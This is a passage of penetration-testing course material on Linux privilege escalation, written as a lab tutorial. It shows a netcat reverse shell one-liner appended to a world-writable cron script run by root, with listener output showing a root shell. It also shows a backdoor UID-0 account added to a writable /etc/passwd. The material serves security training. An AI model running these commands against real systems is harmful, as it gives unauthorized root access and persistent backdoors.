# PEN-200 Module 18 - Linux Privilege Escalation - Learning Unit 18.3 (portal capture)

Note: the portal renders the whole module as one continuous scroll page (per-section URLs are not exposed as links; the page URL stays at the open lesson):
https://portal.offsec.com/courses/pen-200-44065/learning/linux-privilege-escalation-45403/insecure-system-components-45457/abusing-setuid-binaries-and-capabilities-45411

TOC after 18.3: 18.4 Insecure system components (18.4.1 Abusing setuid binaries and capabilities; 18.4.2 Abusing sudo; 18.4.3 Exploiting kernel vulnerabilities); 18.5 Wrapping up

## 18.3. Insecure file permissions
URL: https://portal.offsec.com/courses/pen-200-44065/learning/linux-privilege-escalation-45403/insecure-file-permissions (section within module page; see note above)

This Learning Unit covers the following Learning Objectives:

- Abuse Insecure Cron Jobs to Escalate Privileges
- Abuse Insecure File Permissions to Escalate Privileges

In this Learning Unit, we'll inspect how misconfigured file permissions might lead to different paths for privilege escalation.

## 18.3.1. Abusing cron jobs
URL: (section within module page; see note above)

Let's focus on another family of privilege escalation techniques and learn how to leverage insecure file permissions. For this section, we will assume that we have already gained access to our Linux target machine as an unprivileged user.

To leverage insecure file permissions, we must locate an executable file that not only allows us write access, but also runs at an elevated privilege level. On a Linux system, the cron time-based job scheduler is a prime target, since system-level scheduled jobs are executed with root user privileges and system administrators often create scripts for cron jobs with insecure permissions.

For this example, we will SSH into the VM 1 as the joe user, providing offsec as a password. In a previous section, we demonstrated where to check the filesystem for installed cron jobs on a target system. We could also inspect the cron log file (/var/log/cron.log) for running cron jobs:

```
joe@debian-privesc:~$ grep "CRON" /var/log/syslog
...
Aug 25 04:56:07 debian-privesc cron[463]: (CRON) INFO (pidfile fd = 3)
Aug 25 04:56:07 debian-privesc cron[463]: (CRON) INFO (Running @reboot jobs)
Aug 25 04:57:01 debian-privesc CRON[918]:  (root) CMD (/bin/bash /home/joe/.scripts/user_backups.sh)
Aug 25 04:58:01 debian-privesc CRON[1043]: (root) CMD (/bin/bash /home/joe/.scripts/user_backups.sh)
Aug 25 04:59:01 debian-privesc CRON[1223]: (root) CMD (/bin/bash /home/joe/.scripts/user_backups.sh)
```
Listing 35 - Inspecting the cron log file

It appears that a script called user_backups.sh under /home/joe/ is executed in the context of the root user. Judging by the timestamps, it seems that this job runs once every minute.

Since we know the location of the script, we can inspect its contents and permissions.

```
joe@debian-privesc:~$ cat /home/joe/.scripts/user_backups.sh
#!/bin/bash

cp -rf /home/joe/ /var/backups/joe/

joe@debian-privesc:~$ ls -lah /home/joe/.scripts/user_backups.sh
-rwxrwxrw- 1 root root 49 Aug 25 05:12 /home/joe/.scripts/user_backups.sh
```
Listing 36 - Showing the content and permissions of the user_backups.sh script

The script itself is fairly straight-forward: it simply copies the user's home directory to the backups subdirectory. The permissions of the script reveal that every local user can write to the file.

Since an unprivileged user can modify the contents of the backup script, we can edit it and add a reverse shell one-liner. If our plan works, we should receive a root-level reverse shell on our attacking machine after, at most, a one-minute period.

```
joe@debian-privesc:~$ cd .scripts

joe@debian-privesc:~/.scripts$ echo >> user_backups.sh

joe@debian-privesc:~/.scripts$ echo "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 192.168.118.2 1234 >/tmp/f" >> user_backups.sh

joe@debian-privesc:~/.scripts$ cat user_backups.sh
#!/bin/bash

cp -rf /home/joe/ /var/backups/joe/


rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 192.168.118.2 1234 >/tmp/f
```
Listing 37 - Inserting a reverse shell one-liner in user_backups.sh

All we must do now is set up a listener on our Kali Linux machine and wait for the cron job to execute:

```
kali@kali:~$ nc -lnvp 1234
listening on [any] 1234 ...
connect to [192.168.118.2] from (UNKNOWN) [192.168.50.214] 57698
/bin/sh: 0: can't access tty; job control turned off
# id
uid=0(root) gid=0(root) groups=0(root)
```
Listing 38 - Getting a root shell from our target

As shown in the previous listing, the cron job did execute, as well as the reverse shell one-liner. We have successfully elevated our privileges and have access to a root shell on the target.

Although this was a simple example, it is not uncommon to find similar situations in the field since administrators are often more focused on pushing systems into production rather than securing script file permissions.

### Resources / Labs

Some of the labs require you to start the target machine(s) below.
Please note that the IP addresses assigned to your target machines may not match those referenced in the Module text and video.

- Linux Privilege Escalation - Abusing Cron Jobs - VM #1
- Linux Privilege Escalation - Abusing Cron Jobs - VM #2

Exercises (not answered):

1. (VM #1) Connect to VM 1 and repeat the steps discussed in this section in order to obtain a root shell. Which log file holds information about cron job activities? Include the full path in the answer.
2. (VM #2) Connect to VM 2 and look for another misconfigured cron job. Once found, exploit it and obtain a root shell in order to get a flag.

## 18.3.2. Abusing password authentication
URL: (section within module page; see note above)

Unless a centralized credential system such as Active Directory or LDAP is used, Linux passwords are generally stored in /etc/shadow, which is not readable by normal users. Historically however, password hashes, along with other account information, were stored in the world-readable file /etc/passwd. For backwards compatibility, if a password hash is present in the second column of an /etc/passwd user record, it is considered valid for authentication and it takes precedence over the respective entry in /etc/shadow, if available. This means that if we can write into /etc/passwd, we can effectively set an arbitrary password for any account.

Let's demonstrate this. In a previous section, we showed that our Debian client may be vulnerable to privilege escalation because the /etc/passwd permissions were not set correctly. To escalate our privileges, let's add another superuser (root2) and the corresponding password hash to /etc/passwd. We will first generate the password hash using the openssl tool and the passwd argument. By default, if no other option is specified, openssl will generate a hash using the crypt algorithm, a supported hashing mechanism for Linux authentication.

The output of the OpenSSL passwd command may vary depending on the system executing it. On older systems, it may default to the DES algorithm, while on some newer systems it could output the password in MD5 format.

Once we have the generated hash, we will add a line to /etc/passwd using the appropriate format:

```
joe@debian-privesc:~$ openssl passwd w00t
Fdzt.eqJQ4s0g

joe@debian-privesc:~$ echo "root2:Fdzt.eqJQ4s0g:0:0:root:/root:/bin/bash" >> /etc/passwd

joe@debian-privesc:~$ su root2
Password: w00t

root@debian-privesc:/home/joe# id
uid=0(root) gid=0(root) groups=0(root)
```
Listing 39 - Escalating privileges by editing /etc/passwd

As shown in Listing 39, the root2 user and the w00t password hash in our /etc/passwd record were followed by the user id (UID) zero and the group id (GID) zero. These zero values specify that the account we created is a superuser Linux account. Finally, in order to verify that our modifications were valid, we used su to switch our standard user to the newly created root2 account, then issued the id command to show that we indeed have root privileges.

Even though finding /etc/passwd world-writable might seem unlikely, many organizations implement hybrid integrations with third-party vendors that may compromise security for easier usability.

### Resources / Labs

- Linux Privilege Escalation - Abusing Password Authentication - VM #1
- Linux Privilege Escalation - Abusing Password Authentication - VM #2

Exercises (not answered):

1. (VM #1) Connect to VM 1 and repeat the steps discussed in this section in order to obtain a root shell. Which hashing algorithm has been used to encrypt the attacker's password?
2. (VM #2) Connect to VM 2 and get the flag by elevating to a root shell through password authentication abuse.
